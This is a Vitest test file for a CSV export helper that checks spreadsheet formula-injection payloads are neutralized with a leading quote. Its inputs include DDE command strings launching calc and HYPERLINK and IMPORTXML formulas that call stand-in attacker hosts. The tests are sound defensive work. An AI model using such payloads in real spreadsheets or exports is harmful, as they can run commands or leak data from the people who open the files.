import { describe, expect, it } from "vitest";
import { buildCsvContent, sanitizeCsvCell } from "@/app/utils/csvExport";

describe("CSV export & formula-injection neutralization", () => {
  it("neutralizes leading =, +, -, @, tab, and CR characters (including after spaces)", () => {
    expect(sanitizeCsvCell("=SUM(A1:A5)")).toBe(`"'=SUM(A1:A5)"`);
    expect(sanitizeCsvCell("+cmd|' /C calc'!A0")).toBe(`"'+cmd|' /C calc'!A0"`);
    expect(sanitizeCsvCell("-2+3+cmd|' /C calc'!A0")).toBe(
      `"'-2+3+cmd|' /C calc'!A0"`,
    );
    expect(sanitizeCsvCell("@SUM(1+1)")).toBe(`"'@SUM(1+1)"`);
    expect(sanitizeCsvCell("  =HYPERLINK(\"https://evil.example\")")).toBe(
      `"'  =HYPERLINK(""https://evil.example"")"`,
    );
    expect(sanitizeCsvCell("\t=1+1")).toBe(`"'\t=1+1"`);
  });

  it("leaves safe values unprefixed and applies standard RFC-4180 escaping", () => {
    expect(sanitizeCsvCell("2026-12-23T10:00:00Z")).toBe("2026-12-23T10:00:00Z");
    expect(sanitizeCsvCell(42)).toBe("42");
    expect(sanitizeCsvCell(null)).toBe("");
    expect(sanitizeCsvCell(undefined)).toBe("");
    expect(sanitizeCsvCell("Fever, Cough")).toBe(`"Fever, Cough"`);
    expect(sanitizeCsvCell('Said "urgent"')).toBe(`"Said ""urgent"""`);
  });

  it("builds complete sanitized CSV documents with headers and rows", () => {
    const csv = buildCsvContent(
      ["actor_email", "summary"],
      [
        ["admin@tala.demo", "=IMPORTXML(\"https://attacker.test\",\"//a\")"],
        ["staff@tala.demo", "Published Dengue Guide"],
      ],
    );

    const lines = csv.split("\n");
    expect(lines).toHaveLength(3);
    expect(lines[0]).toBe("actor_email,summary");
    expect(lines[1]).toBe(
      `admin@tala.demo,"'=IMPORTXML(""https://attacker.test"",""//a"")"`,
    );
    expect(lines[2]).toBe("staff@tala.demo,Published Dengue Guide");
  });
});
